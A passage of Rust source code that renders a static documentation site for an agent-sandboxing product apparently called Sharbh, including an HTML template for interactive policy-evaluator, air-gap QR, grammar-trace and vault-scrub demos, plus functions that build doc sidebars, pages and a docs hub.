<div class=\"nx-stepper nx-stepper--4\" role=\"region\" aria-label=\"Developer Proof Studio tabs\">\n\
<input class=\"nx-sr-in nx-step-in-1\" type=\"radio\" name=\"studio-tab\" id=\"studio-tab-1\" checked>\
<input class=\"nx-sr-in nx-step-in-2\" type=\"radio\" name=\"studio-tab\" id=\"studio-tab-2\">\
<input class=\"nx-sr-in nx-step-in-3\" type=\"radio\" name=\"studio-tab\" id=\"studio-tab-3\">\
<input class=\"nx-sr-in nx-step-in-4\" type=\"radio\" name=\"studio-tab\" id=\"studio-tab-4\">\n\
<div class=\"nx-step-rail\">\
<div class=\"nx-step-track\"><div class=\"nx-step-fill\"></div></div>\
<div class=\"nx-step-tabs\">\
<label class=\"nx-step-btn nx-step-lbl-1\" for=\"studio-tab-1\"><span class=\"nx-step-num\">1</span><span>Policy &amp; Org Lock</span></label>\
<label class=\"nx-step-btn nx-step-lbl-2\" for=\"studio-tab-2\"><span class=\"nx-step-num\">2</span><span>Air-Gap QR Transfer</span></label>\
<label class=\"nx-step-btn nx-step-lbl-3\" for=\"studio-tab-3\"><span class=\"nx-step-num\">3</span><span>JSON Grammar Traces</span></label>\
<label class=\"nx-step-btn nx-step-lbl-4\" for=\"studio-tab-4\"><span class=\"nx-step-num\">4</span><span>Vaults &amp; Scrub</span></label>\
</div></div>\n\
<div class=\"nx-step-pane nx-step-pane-1\" id=\"org-mdm\">\n\
<div class=\"nx-island-stage\">\n\
<div class=\"nx-island-stage-head\">\
<span class=\"nx-island-stage-title\">Cedar &amp; Org Lock Evaluator</span>\
<div class=\"nx-badges\">{live_badge}<span class=\"nx-badge nx-badge--info\">Browser WASM &middot; Sample Input</span><span class=\"nx-badge nx-badge--accent\">SHA-256 SRI</span><span class=\"nx-badge\">worker-src 'none'</span></div>\
</div>\n\
<div class=\"srx-studio-grid\">\n\
<label class=\"srx-studio-field\" for=\"srx-preset\"><span>Scenario Preset</span>\
<select class=\"srx-studio-select\" id=\"srx-preset\">\
<option value=\"0\" data-v=\"0,1,3,2,2,32,1,1,0,1\" selected>Org Lock blocks repo downgrade (Autonomy + Egress)</option>\
<option value=\"1\" data-v=\"0,1,1,1,0,32,2,1,1,3\">Repo attempts forbidden llm.base_url override</option>\
<option value=\"2\" data-v=\"0,1,1,1,0,32,2,1,1,9\">Org 1-of-3 emergency freeze blocks write</option>\
<option value=\"3\" data-v=\"0,0,3,2,1,0,3,2,2,0\">inv-2: High autonomy in worktree-only tier</option>\
<option value=\"4\" data-v=\"0,0,1,1,1,1,2,1,1,1\">inv-3b: Tainted shell command</option>\
<option value=\"5\" data-v=\"5,8,1,1,1,4,2,1,1,1\">inv-4: Voice-only destructive confirmation</option>\
<option value=\"6\" data-v=\"0,1,1,1,0,32,2,1,1,1\">Clean supervised file write (ALLOW)</option>\
</select></label>\n\
<label class=\"srx-studio-field\" for=\"srx-principal\"><span>Principal</span>\
<select class=\"srx-studio-select\" id=\"srx-principal\">\
<option value=\"0\" selected>Agent</option>\
<option value=\"1\">Worker</option>\
<option value=\"2\">Plugin</option>\
<option value=\"3\">Peer</option>\
<option value=\"4\">TvKioskPeer</option>\
<option value=\"5\">HumanUser</option>\
</select></label>\n\
<label class=\"srx-studio-field\" for=\"srx-action\"><span>Action</span>\
<select class=\"srx-studio-select\" id=\"srx-action\">\
<option value=\"0\">ExecCommand</option>\
<option value=\"1\" selected>WriteFile</option>\
<option value=\"2\">ForcePush</option>\
<option value=\"3\">EgressHttp</option>\
<option value=\"4\">InjectSecret</option>\
<option value=\"5\">InstallPlugin</option>\
<option value=\"6\">MutatePlan</option>\
<option value=\"7\">DispatchPlanTask</option>\
<option value=\"8\">ConfirmDestructive</option>\
<option value=\"9\">ReadWallboard</option>\
</select></label>\n\
<label class=\"srx-studio-field\" for=\"srx-autonomy\"><span>Requested Autonomy</span>\
<select class=\"srx-studio-select\" id=\"srx-autonomy\">\
<option value=\"0\">Manual</option>\
<option value=\"1\">PairXp</option>\
<option value=\"2\">SupervisedWave</option>\
<option value=\"3\" selected>DarkFactory</option>\
</select></label>\n\
<label class=\"srx-studio-field\" for=\"srx-tier\"><span>Requested Sandbox</span>\
<select class=\"srx-studio-select\" id=\"srx-tier\">\
<option value=\"0\">Tier1MicroVm</option>\
<option value=\"1\">Tier2OsSandbox</option>\
<option value=\"2\" selected>Tier3WorktreeOnly</option>\
</select></label>\n\
<label class=\"srx-studio-field\" for=\"srx-egress\"><span>Requested Egress</span>\
<select class=\"srx-studio-select\" id=\"srx-egress\">\
<option value=\"0\">AirgapLocal</option>\
<option value=\"1\">LanVpnMesh</option>\
<option value=\"2\" selected>InternetRelay</option>\
</select></label>\n\
<label class=\"srx-studio-field\" for=\"srx-org-autonomy\"><span>Org Autonomy Ceiling</span>\
<select class=\"srx-studio-select\" id=\"srx-org-autonomy\">\
<option value=\"0\">Manual</option>\
<option value=\"1\" selected>PairXp</option>\
<option value=\"2\">SupervisedWave</option>\
<option value=\"3\">DarkFactory</option>\
</select></label>\n\
<label class=\"srx-studio-field\" for=\"srx-org-tier\"><span>Org Sandbox Ceiling</span>\
<select class=\"srx-studio-select\" id=\"srx-org-tier\">\
<option value=\"0\">Tier1MicroVm</option>\
<option value=\"1\" selected>Tier2OsSandbox</option>\
<option value=\"2\">Tier3WorktreeOnly</option>\
</select></label>\n\
<label class=\"srx-studio-field\" for=\"srx-org-egress\"><span>Org Egress Ceiling</span>\
<select class=\"srx-studio-select\" id=\"srx-org-egress\">\
<option value=\"0\" selected>AirgapLocal</option>\
<option value=\"1\">LanVpnMesh</option>\
<option value=\"2\">InternetRelay</option>\
</select></label>\n\
</div>\n\
<div class=\"srx-studio-checks\" role=\"group\" aria-label=\"Org Lock and mode flags\">\n\
<label class=\"srx-studio-check\"><input type=\"checkbox\" id=\"srx-org-active\" checked><span>Org Lock active</span></label>\n\
<label class=\"srx-studio-check\"><input type=\"checkbox\" id=\"srx-plan-ro\"><span>Read-only plan mode</span></label>\n\
<label class=\"srx-studio-check\"><input type=\"checkbox\" id=\"srx-org-freeze\"><span>1-of-3 emergency freeze</span></label>\n\
<label class=\"srx-studio-check\"><input type=\"checkbox\" id=\"srx-repo-llm\"><span>Repo sets llm.base_url</span></label>\n\
<label class=\"srx-studio-check\"><input type=\"checkbox\" id=\"srx-repo-hooks\"><span>Repo disables fail-closed hooks</span></label>\n\
</div>\n\
<div class=\"srx-studio-checks\" role=\"group\" aria-label=\"Policy context flags\">\n\
<label class=\"srx-studio-check\"><input type=\"checkbox\" id=\"srx-tainted\"><span>Tainted input</span></label>\n\
<label class=\"srx-studio-check\"><input type=\"checkbox\" id=\"srx-protected\"><span>Protected path</span></label>\n\
<label class=\"srx-studio-check\"><input type=\"checkbox\" id=\"srx-voice\"><span>Voice confirmed</span></label>\n\
<label class=\"srx-studio-check\"><input type=\"checkbox\" id=\"srx-approved\"><span>Human approved</span></label>\n\
<label class=\"srx-studio-check\"><input type=\"checkbox\" id=\"srx-biometric\"><span>Biometric proof</span></label>\n\
<label class=\"srx-studio-check\"><input type=\"checkbox\" id=\"srx-pinned\" checked><span>Pinned allowlist</span></label>\n\
<label class=\"srx-studio-check\"><input type=\"checkbox\" id=\"srx-declass\"><span>Declassified receipt</span></label>\n\
</div>\n\
<div class=\"nx-studio-actions\"><button type=\"button\" class=\"btn nx-studio-btn\" id=\"studio-copy\">Copy Permalink</button><button type=\"button\" class=\"btn nx-studio-btn\" id=\"studio-reset\">Reset Defaults</button></div>\n\
<p class=\"nx-studio-banner\" id=\"studio-status\" data-state=\"danger\" role=\"status\" aria-live=\"polite\">{status_text}</p>\n\
{flow_svg}\
<pre class=\"srx-studio-out\" id=\"studio-out\" tabindex=\"0\"><code>{{\n  &quot;provenance&quot;: &quot;Browser WASM · Sample Input&quot;,\n  &quot;decision&quot;: &quot;DENY&quot;,\n  &quot;principal&quot;: &quot;Agent&quot;,\n  &quot;action&quot;: &quot;WriteFile&quot;,\n  &quot;org_lock_active&quot;: true,\n  &quot;plan_readonly&quot;: false,\n  &quot;requested_axes&quot;: {{\n    &quot;autonomyMode&quot;: &quot;DarkFactory&quot;,\n    &quot;sandboxTier&quot;: &quot;Tier3WorktreeOnly&quot;,\n    &quot;egressTier&quot;: &quot;InternetRelay&quot;\n  }},\n  &quot;effective_axes&quot;: {{\n    &quot;autonomyMode&quot;: &quot;PairXp&quot;,\n    &quot;sandboxTier&quot;: &quot;Tier2OsSandbox&quot;,\n    &quot;egressTier&quot;: &quot;AirgapLocal&quot;\n  }},\n  &quot;org_clamps&quot;: [&quot;autonomyMode&quot;, &quot;sandboxTier&quot;, &quot;egressTier&quot;],\n  &quot;forbid_rules&quot;: [&quot;org-mdm-tighten-only-autonomy&quot;, &quot;org-mdm-tighten-only-sandbox&quot;, &quot;org-mdm-tighten-only-egress&quot;],\n  &quot;advice&quot;: []\n}}</code></pre>\n\
</div>\n\
</div>\n\
<div class=\"nx-step-pane nx-step-pane-2\" id=\"optical\">\n\
<div class=\"nx-island-stage\">\n\
<div class=\"nx-island-stage-head\">\
<span class=\"nx-island-stage-title\">RFC 9285 Base45 Optical QR Lab</span>\
<div class=\"nx-badges\">{live_badge}<span class=\"nx-badge nx-badge--info\">Browser WASM &middot; Sample Input</span><span class=\"nx-badge nx-badge--accent\">Zero Camera API</span><span class=\"nx-badge\">SHA-256 Commitment</span></div>\
</div>\n\
<p>Move compact unsigned workspace frontier waterlines across an air gap. Every frame prepends <code>SRX-FRONTIER-V1:1/1:</code> and fits inside ISO/IEC 18004 Alphanumeric QR Codes (Versions 1-12 live in browser; Version 40-L max <code>4,296</code> chars in CLI).</p>\n\
<div class=\"srx-studio-grid\">\n\
<label class=\"srx-studio-field\" for=\"srx-opt-ws\"><span>Workspace ID</span><input class=\"srx-studio-select\" type=\"text\" id=\"srx-opt-ws\" value=\"sharbh-airgap-ws.1\"></label>\n\
<label class=\"srx-studio-field\" for=\"srx-opt-head\"><span>Repo Head OID (40 or 64 hex)</span><input class=\"srx-studio-select\" type=\"text\" id=\"srx-opt-head\" value=\"abababababababababababababababababababab\"></label>\n\
<label class=\"srx-studio-field\" for=\"srx-opt-crdt\"><span>CRDT Frontier BLAKE3 (64 hex)</span><input class=\"srx-studio-select\" type=\"text\" id=\"srx-opt-crdt\" value=\"cdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcd\"></label>\n\
</div>\n\
<div class=\"nx-studio-actions\">\
<button type=\"button\" class=\"btn btn-primary nx-studio-btn\" id=\"opt-encode\">Encode QR Frame</button>\
<button type=\"button\" class=\"btn nx-studio-btn\" id=\"opt-send\">Send Frame to Decoder</button>\
<button type=\"button\" class=\"btn nx-studio-btn\" id=\"opt-tamper\">Tamper 1 Char</button>\
</div>\n\
<div class=\"srx-qr-wrap\">\n\
<div class=\"srx-qr-plate\"><svg id=\"qr-svg\" viewBox=\"0 0 65 65\" role=\"img\" aria-label=\"Base45 optical frontier QR code (unsigned sample)\"><rect class=\"srx-qr-bg\" width=\"100%\" height=\"100%\"/><path id=\"qr-path\" class=\"srx-qr-fg\" d=\"{DEFAULT_OPTICAL_QR_PATH}\"/></svg></div>\n\
<div>\
<p class=\"muted\"><strong>Phone-camera note:</strong> Scanning with a phone camera displays raw offline Base45 text, not a web link.</p>\
<p class=\"muted\"><strong>Honesty notice:</strong> Base45 alone carries no signature. This lab checks a SHA-256 commitment over canonical unsigned bytes. Detached post-quantum composite signing runs locally via <code>srx bundle frontier export</code> and <code>import</code>.</p>\
<pre class=\"nx-step-code\" id=\"opt-frame\"><code>{DEFAULT_OPTICAL_FRAME}</code></pre>\
</div>\n\
</div>\n\
<label class=\"srx-studio-field\" for=\"srx-opt-sha\"><span>Expected Commitment SHA-256 (optional pin for tamper detection)</span><input class=\"srx-studio-select\" type=\"text\" id=\"srx-opt-sha\" value=\"{DEFAULT_OPTICAL_SHA256}\"></label>\n\
<label class=\"srx-studio-field\" for=\"srx-opt-in\"><span>Paste Optical Frame to Decode</span><textarea class=\"srx-studio-area\" id=\"srx-opt-in\" placeholder=\"SRX-FRONTIER-V1:1/1:...\"></textarea></label>\n\
<div class=\"nx-studio-actions\"><button type=\"button\" class=\"btn nx-studio-btn\" id=\"opt-decode\">Decode &amp; Verify</button></div>\n\
<p class=\"nx-studio-banner\" id=\"opt-status\" data-state=\"info\" role=\"status\" aria-live=\"polite\">Static QR V10-L specimen ready &middot; run <code>srx demo --lab optical</code> locally</p>\n\
<pre class=\"srx-studio-out\" id=\"opt-out\" tabindex=\"0\"><code>{{\n  &quot;provenance&quot;: &quot;Browser WASM · Sample Input&quot;,\n  &quot;verdict&quot;: &quot;STATIC SPECIMEN (UNSIGNED)&quot;,\n  &quot;qr_version&quot;: 10,\n  &quot;commitment_sha256&quot;: &quot;{DEFAULT_OPTICAL_SHA256}&quot;\n}}</code></pre>\n\
</div>\n\
</div>\n\
<div class=\"nx-step-pane nx-step-pane-3\" id=\"grammar\">\n\
<div class=\"nx-step-eye\">TAB 03 &middot; STAGE-0 CONSTRAINED DECODING &middot; 0 B JS</div>\n\
<h3>Build-Verified JSON Grammar Token Masks</h3>\n\
<div class=\"nx-badge-row\"><span class=\"nx-badge nx-badge--ok\">Build-Verified Trace</span><span class=\"nx-badge\">0 B JS</span><span class=\"nx-badge nx-badge--info\">No Fake Browser LLM</span></div>\n\
<p>{grammar_disclaimer}</p>\n\
<pre class=\"nx-step-code\"><code>Schema: {grammar_schema}\nWhitespace cap: {grammar_ws}</code></pre>\n\
<div class=\"nx-accordion\">\n{grammar_cases_html}</div>\n
<p class=\"muted\">Run locally: <code>cargo build -p srx-llm --features local-infer --bin srx-llm</code> then <code>srx demo --lab grammar --bin-dir target/debug</code> (or <code>srx-llm grammar-trace --json</code>).</p>\n\
</div>\n\
<div class=\"nx-step-pane nx-step-pane-4\" id=\"scrub\">\n\
<div class=\"nx-island-stage\">\n\
<div class=\"nx-island-stage-head\">\
<span class=\"nx-island-stage-title\">Sensitive Vaults &amp; Memory Scrub (ADR-0027)</span>\
<div class=\"nx-badges\">{live_badge}<span class=\"nx-badge nx-badge--info\">Live Code &middot; Browser Policy Mirror (Sample Vault State)</span><span class=\"nx-badge\">inv-16a..inv-16f</span></div>\
</div>\n\
<p>Test <code>SyncVault</code> access rules for Vault 0&ndash;4 and preview a deterministic <code>HistoryMemory</code> purge tombstone SHA-256. Real BYOK zeroization and SQLite custody run locally via <code>srx demo --lab scrub</code>.</p>\n\
<div class=\"srx-studio-grid\">\n\
<label class=\"srx-studio-field\" for=\"srx-v-preset\"><span>Vault Scenario Preset</span>\
<select class=\"srx-studio-select\" id=\"srx-v-preset\">\
<option value=\"0\" data-v=\"1,2,4,1,0\" selected>inv-16e: SecurityPolicy write without ApprovalReceipt</option>\
<option value=\"1\" data-v=\"1,2,4,1,4\">inv-16e: SecurityPolicy write with ApprovalReceipt (ALLOW)</option>\
<option value=\"2\" data-v=\"0,3,4,0,0\">inv-16f: Secrets read without device attestation</option>\
<option value=\"3\" data-v=\"0,3,4,1,0\">inv-16f: Secrets read with attestation tier 1 (ALLOW)</option>\
<option value=\"4\" data-v=\"1,4,4,1,8\">Vault 4: HistoryMemory purge tombstone preview (ALLOW)</option>\
<option value=\"5\" data-v=\"0,1,4,1,1\">inv-16a: TvKiosk reads Vault 1 Workspace</option>\
<option value=\"6\" data-v=\"0,0,4,1,2\">inv-16c: Vault sync blocked in AirgapLocal</option>\
<option value=\"7\" data-v=\"2,0,3,1,0\">inv-16d: BindIdentity from untrusted repo context</option>\
</select></label>\n\
<label class=\"srx-studio-field\" for=\"srx-v-act\"><span>Action</span>\
<select class=\"srx-studio-select\" id=\"srx-v-act\">\
<option value=\"0\">SyncVaultRead</option>\
<option value=\"1\" selected>SyncVaultWrite</option>\
<option value=\"2\">BindIdentity</option>\
</select></label>\n\
<label class=\"srx-studio-field\" for=\"srx-v-kind\"><span>Vault Kind</span>\
<select class=\"srx-studio-select\" id=\"srx-v-kind\">\
<option value=\"0\">AppearanceWallboard (Vault 0)</option>\
<option value=\"1\">Workspace (Vault 1)</option>\
<option value=\"2\" selected>SecurityPolicy (Vault 2)</option>\
<option value=\"3\">Secrets (Vault 3)</option>\
<option value=\"4\">HistoryMemory (Vault 4)</option>\
</select></label>\n\
<label class=\"srx-studio-field\" for=\"srx-v-rank\"><span>Source Trust Rank</span>\
<select class=\"srx-studio-select\" id=\"srx-v-rank\">\
<option value=\"1\">RepoUnverified (1)</option>\
<option value=\"3\">WorkspaceTrusted (3)</option>\
<option value=\"4\" selected>OperatorSigned (4)</option>\
</select></label>\n\
<label class=\"srx-studio-field\" for=\"srx-v-att\"><span>Attestation Tier</span>\
<select class=\"srx-studio-select\" id=\"srx-v-att\">\
<option value=\"0\">0 (Unattested)</option>\
<option value=\"1\" selected>1 (Hardware Key / Enclave)</option>\
<option value=\"2\">2 (Measured Boot)</option>\
</select></label>\n\
</div>\n\
<div class=\"srx-studio-checks\" role=\"group\" aria-label=\"Vault context flags\">\n\
<label class=\"srx-studio-check\"><input type=\"checkbox\" id=\"srx-v-tv\"><span>TvKiosk peer</span></label>\
<label class=\"srx-studio-check\"><input type=\"checkbox\" id=\"srx-v-air\"><span>AirgapLocal egress</span></label>\
<label class=\"srx-studio-check\"><input type=\"checkbox\" id=\"srx-v-app\"><span>Verified ApprovalReceipt</span></label>\
<label class=\"srx-studio-check\"><input type=\"checkbox\" id=\"srx-v-scr\"><span>Include scrub tombstone preview</span></label>\
</div>\n\
<p class=\"nx-studio-banner\" id=\"vault-status\" data-state=\"danger\" role=\"status\" aria-live=\"polite\">DENY &middot; SecurityPolicy SyncVaultWrite &middot; 1 forbid rule(s) &middot; 0 Hz idle</p>\n\
<pre class=\"srx-studio-out\" id=\"vault-out\" tabindex=\"0\"><code>{{\n  &quot;provenance&quot;: &quot;Live Code · Browser Policy Mirror (Sample Vault State)&quot;,\n  &quot;decision&quot;: &quot;DENY&quot;,\n  &quot;action&quot;: &quot;SyncVaultWrite&quot;,\n  &quot;vault_kind&quot;: &quot;SecurityPolicy&quot;,\n  &quot;forbid_rules&quot;: [&quot;inv-16e-identity-policy-vault-approval&quot;],\n  &quot;custody_note&quot;: &quot;Real BYOK zeroization and SQLite Vault 2-4 custody run locally via srx demo --lab scrub.&quot;\n}}</code></pre>\n\
</div>\n\
</div>\n\
</div>\n\
<p class=\"btn-row\">\
<a class=\"btn\" href=\"{}\">Open Attack vs. Contain</a>\
<a class=\"btn\" href=\"{}\">Launch 6 Arcade Labs</a>\
<a class=\"btn\" href=\"{}\">Read Sandbox Spec</a>\
</p>\n\
<aside class=\"card\" aria-label=\"Act-2 Labs federated studios\">\n\
<div class=\"eyebrow\">ACT-2 LABS (&le; 10%) &middot; TRACK A ZERO-DEPENDENCY INDEPENDENCE (ADR-0009)</div>\n\
<p class=\"muted\">Sharbh Track A stays permanently in pure Rust with zero Cargo edges to Track B. Explore optional federated studios separately: <a href=\"https://shulni.dev/learn/studio/\" rel=\"noopener noreferrer\" target=\"_blank\">Shulni Compiler Studio</a> (<code>Real Compiler Front-End &middot; SMT Proof Runs Locally</code>) &middot; <a href=\"https://prangri.dev/play/studio/\" rel=\"noopener noreferrer\" target=\"_blank\">Prangri SBC Studio</a> (<code>Real Software Framebuffer &middot; OS Bridges Run Locally</code>) &middot; <a href=\"https://mandrh.dev/play/studio/\" rel=\"noopener noreferrer\" target=\"_blank\">Mandrh Compartment Studio</a> (<code>Real #![no_std] Capability Simulator &middot; Hardware UKI Runs Locally</code>).</p>\n\
</aside>\n",
        html_escape(&resolver.href("/")),
        html_escape(&resolver.href("/learn/")),
        icon("shield"),
        html_escape(&resolver.href("/contain/")),
        html_escape(&resolver.href("/learn/play/")),
        html_escape(&resolver.href("/docs/specs/sandbox/")),
        grammar_disclaimer = html_escape(&traces.disclaimer),
        grammar_schema = html_escape(&traces.json_schema),
        grammar_ws = html_escape(&traces.whitespace_pattern),
        grammar_cases_html = grammar_cases_html,
        flow_svg = crate::nx::render_flow(&crate::nx::NxFlow {
            id: "srx-flow",
            aria_label: "Cedar and Org Lock evaluation pipeline",
            nodes: &[
                crate::nx::NxFlowNode {
                    id: "srx-f1",
                    eyebrow: "01 Request",
                    title: "Principal & Action",
                    sub: "Agent / WriteFile",
                    tone: crate::nx::NxTone::Info,
                },
                crate::nx::NxFlowNode {
                    id: "srx-f2",
                    eyebrow: "02 Posture",
                    title: "3-Axis + Org Lock",
                    sub: "DarkFactory -> PairXp",
                    tone: crate::nx::NxTone::Info,
                },
                crate::nx::NxFlowNode {
                    id: "srx-f3",
                    eyebrow: "03 Cedar Gate",
                    title: "Tighten-Only Rule",
                    sub: "org-mdm-tighten-only",
                    tone: crate::nx::NxTone::Danger,
                },
                crate::nx::NxFlowNode {
                    id: "srx-f4",
                    eyebrow: "04 Decision",
                    title: "Verdict",
                    sub: "DENY",
                    tone: crate::nx::NxTone::Danger,
                },
            ],
        }),
    )
}

fn doc_route(target: SiteTarget, base: &str, doc: &DocPage) -> String {
    if target == SiteTarget::Website {
        if doc.rel_path == "features/matrix.md" {
            return "/matrix/".to_owned();
        }
        if doc.rel_path == "design/roadmap.md" {
            return "/roadmap/".to_owned();
        }
    }
    format!("{base}/{}/", doc.slug)
}

fn render_doc_sidebar(
    target: SiteTarget,
    data: &SiteData,
    p: &DocPrefix,
    resolver: &UrlResolver,
    active_route: &str,
) -> String {
    let mut s = String::from("<aside class=\"doc-sidebar\" aria-label=\"Documentation\">\n");
    let groups: &[(&str, &str, &[DocPage])] = &[
        ("Core Guides", p.guides, &data.guide_docs),
        ("Core Principles", p.principles, &data.principles_docs),
        ("Crate Specs", p.specs, &data.specs_docs),
        ("ADRs", p.adr, &data.adr_docs),
        ("Features", p.features, &data.feature_docs),
        ("Research", p.research, &data.research_briefs),
    ];
    for (heading, base, docs) in groups {
        if docs.is_empty() {
            continue;
        }
        let open_attr = if active_route.starts_with(&format!("{base}/")) {
            " open"
        } else {
            ""
        };
        s.push_str(&format!(
            "<details class=\"nav-group\"{open_attr}><summary><span>{heading}</span><span>{}</span></summary>\n<ul class=\"doc-nav-list\">\n",
            docs.len()
        ));
        for d in *docs {
            let route = doc_route(target, base, d);
            let current = if route == active_route {
                " aria-current=\"page\""
            } else {
                ""
            };
            s.push_str(&format!(
                "<li><a href=\"{}\"{current}>{}</a></li>\n",
                resolver.href(&route),
                html_escape(&d.title)
            ));
        }
        s.push_str("</ul></details>\n");
    }
    s.push_str("</aside>\n");
    s
}

#[allow(clippy::too_many_arguments)]
fn emit_doc_section(
    ctx: &ShellCtx<'_>,
    data: &SiteData,
    p: &DocPrefix,
    route_map: &BTreeMap<String, String>,
    group_label: &str,
    section_base: &str,
    docs: &[DocPage],
    pages: &mut BTreeMap<String, String>,
) {
    let resolver = ctx.resolver;
    for (idx, doc) in docs.iter().enumerate() {
        if ctx.target == SiteTarget::Website
            && (doc.rel_path == "features/matrix.md" || doc.rel_path == "design/roadmap.md")
        {
            continue;
        }
        let route = format!("{section_base}/{}/", doc.slug);
        let rendered = render_markdown_doc_with_assets(
            &doc.body_md,
            &resolver.base_path,
            Some(&doc.source_dir),
            route_map,
            &resolver.asset_versions,
        );
        let sidebar = render_doc_sidebar(ctx.target, data, p, resolver, &route);
        let mut toc_html = String::new();
        if !rendered.toc.is_empty() {
            toc_html.push_str(
                "<aside class=\"doc-toc\" aria-label=\"On this page\">\n\
<div class=\"sidebar-group-title\">On This Page</div>\n<ul>\n",
            );
            for item in &rendered.toc {
                let cls = if item.level == 3 {
                    " class=\"toc-h3\""
                } else {
                    ""
                };
                toc_html.push_str(&format!(
                    "<li><a{cls} href=\"#{}\">{}</a></li>\n",
                    html_escape(&item.slug),
                    html_escape(&item.text)
                ));
            }
            toc_html.push_str("</ul>\n</aside>\n");
        }
        let mut pager =
            String::from("<nav class=\"doc-pager\" aria-label=\"Document pagination\">");
        if idx > 0 {
            let prev = &docs[idx - 1];
            pager.push_str(&format!(
                "<a href=\"{}\"><span class=\"doc-pager-dir\">Previous</span><strong>{}</strong></a>",
                resolver.href(&doc_route(ctx.target, section_base, prev)),
                html_escape(&prev.title)
            ));
        } else {
            pager.push_str("<span></span>");
        }
        if idx + 1 < docs.len() {
            let next = &docs[idx + 1];
            pager.push_str(&format!(
                "<a class=\"doc-pager-next\" href=\"{}\"><span class=\"doc-pager-dir\">Next</span><strong>{}</strong></a>",
                resolver.href(&doc_route(ctx.target, section_base, next)),
                html_escape(&next.title)
            ));
        } else {
            pager.push_str("<span></span>");
        }
        pager.push_str("</nav>\n");
        let minimal_showcase = if doc.rel_path == "design/minimal.md" {
            let contain_href = resolver.href("/contain/");
            format!(
                "{}{}",
                crate::contain::render_minimal_canvas_compare("guide-minimal-cmp"),
                crate::contain::render_minimal_zone0_trust_panel(
                    "guide",
                    None,
                    Some(&contain_href)
                ),
            )
        } else {
            String::new()
        };
        let body = format!(
            "<p class=\"breadcrumb\"><a href=\"{}\">Home</a> / <a href=\"{}\">Docs</a> / <a href=\"{}\">{group_label}</a> / {}</p>\n\
<div class=\"doc-layout\">\n{sidebar}\
<article class=\"doc-article\">\n\
<div class=\"doc-meta-bar\">\
<span class=\"status-pill status-pill--accent\">{group_label}</span>\
<span>{} min read</span>\
<span>Source: <a href=\"https://github.com/Tantrh/sharbh/blob/main/{}\"><code>{}</code></a></span>\
</div>\n{minimal_showcase}{}\n{pager}</article>\n{toc_html}</div>\n",
            resolver.href("/"),
            resolver.href("/docs/"),
            resolver.href(&format!("{section_base}/")),
            html_escape(&doc.title),
            rendered.read_minutes,
            html_escape(&doc.rel_path),
            html_escape(&doc.rel_path),
            rendered.html
        );
        pages.insert(
            route.clone(),
            page_shell(ctx, &route, &doc.title, &doc.summary, &body),
        );
    }
}

fn render_docs_hub(
    target: SiteTarget,
    data: &SiteData,
    p: &DocPrefix,
    resolver: &UrlResolver,
) -> String {
    let total_docs = data.guide_docs.len()
        + data.principles_docs.len()
        + data.specs_docs.len()
        + data.adr_docs.len()
        + data.feature_docs.len()
        + data.research_briefs.len();
    let search_route = match target {
        SiteTarget::Website => "/docs/search/",
        SiteTarget::GhPages => "/search/",
    };
    let mut s = format!(
        "<p class=\"breadcrumb\"><a href=\"{}\">Home</a> / Docs</p>\n\
<div class=\"eyebrow\">{} FULL IN-SITE DOCUMENTATION &middot; {total_docs} RENDERED PAGES</div>\n\
<h1>Sharbh Documentation Hub</h1>\n\
<p class=\"lead\">Filter by role lens below. Every guide, core principle, crate spec, ADR, feature spec, and research brief renders in-site with syntax highlighting, compiled Mermaid SVGs, and TOC sidebars.</p>\n\
<div class=\"btn-row docs-search-cta\"><a class=\"btn btn-primary\" href=\"{}\">{} Search All Corpora</a></div>\n\
<input class=\"filter-input\" type=\"radio\" name=\"rl\" id=\"rl-all\" checked>\
<input class=\"filter-input\" type=\"radio\" name=\"rl\" id=\"rl-intern\">\
<input class=\"filter-input\" type=\"radio\" name=\"rl\" id=\"rl-dev\">\
<input class=\"filter-input\" type=\"radio\" name=\"rl\" id=\"rl-arch\">\
<input class=\"filter-input\" type=\"radio\" name=\"rl\" id=\"rl-pm\">\
<div class=\"filter-bar\">\
<label class=\"filter-pill\" for=\"rl-all\">All ({total_docs})</label>\
<label class=\"filter-pill\" for=\"rl-intern\">Intern</label>\
<label class=\"filter-pill\" for=\"rl-dev\">Developer</label>\
<label class=\"filter-pill\" for=\"rl-arch\">Architect</label>\
<label class=\"filter-pill\" for=\"rl-pm\">Product Manager</label>\
</div>\n<div class=\"grid grid-3 docs-lens-grid spotlight-grid\">\n",
        resolver.href("/"),
        icon("book-open"),
        resolver.href(search_route),
        icon("search")
    );
    let sections: &[(&str, &str, &str, &[DocPage])] = &[
        ("Guide", p.guides, "intern dev arch pm", &data.guide_docs),
        (
            "Principle",
            p.principles,
            "arch dev intern pm",
            &data.principles_docs,
        ),
        ("Spec", p.specs, "dev arch", &data.specs_docs),
        ("ADR", p.adr, "arch dev", &data.adr_docs),
        ("Feature", p.features, "dev pm intern", &data.feature_docs),
        ("Research", p.research, "arch pm", &data.research_briefs),
    ];
    for (badge, base, roles, docs) in sections {
        for d in *docs {
            let dynamic_eyebrow;
            let eyebrow = if *badge == "Guide" {
                if let Some(known) = guide_eyebrow(d.slug.as_str()) {
                    known
                } else {
                    dynamic_eyebrow = format!("Guide &middot; {}", humanize_slug(&d.slug));
                    dynamic_eyebrow.as_str()
                }
            } else {
                badge
            };
            s.push_str(&format!(
                "<a class=\"card-link\" data-roles=\"{roles}\" href=\"{}\"><div><div class=\"eyebrow\">{eyebrow}</div><h3>{}</h3><p class=\"muted\">{}</p></div><span class=\"card-foot\">Read Doc {}</span></a>\n",
                resolver.href(&doc_route(target, base, d)),
                html_escape(&d.title),
                html_escape(&d.summary),
                icon("arrow-right")
            ));
        }
    }
    s.push_str("</div>\n");
    if target == SiteTarget::Website {
        s.push_str(&format!(
            "<section class=\"card card-spacer\"><h2>Product &amp; Parity Hub</h2>\
<p class=\"muted\">Explore offline provider catalogs, cross-surface workflows, settings schemas, migration guides, and enterprise security controls.</p>\
<div class=\"btn-row\">{}</div></section>\n",
            render_parity_hub_buttons(resolver, &[]),
        ));
    }
    s
}

pub(crate) const PARITY_HUB_LINKS: &[(&str, &str)] = &[
    ("/journeys/", "6-Surface Journeys"),
    ("/models/", "42-Provider Models"),
    ("/workflows/", "Multi-Surface Workflows"),
    ("/config/", "Settings &amp; DX"),
    ("/customizations/", "Customizations"),
    ("/ide/", "Native IDE &amp; RSCode"),
    ("/editor/", "Native Editor"),
    ("/outliner/", "Native Outliner"),
    ("/zed/", "Zed &amp; Delta Parity"),
    ("/antigravity/", "Antigravity Parity"),
    ("/t3code/", "T3 Code Parity"),
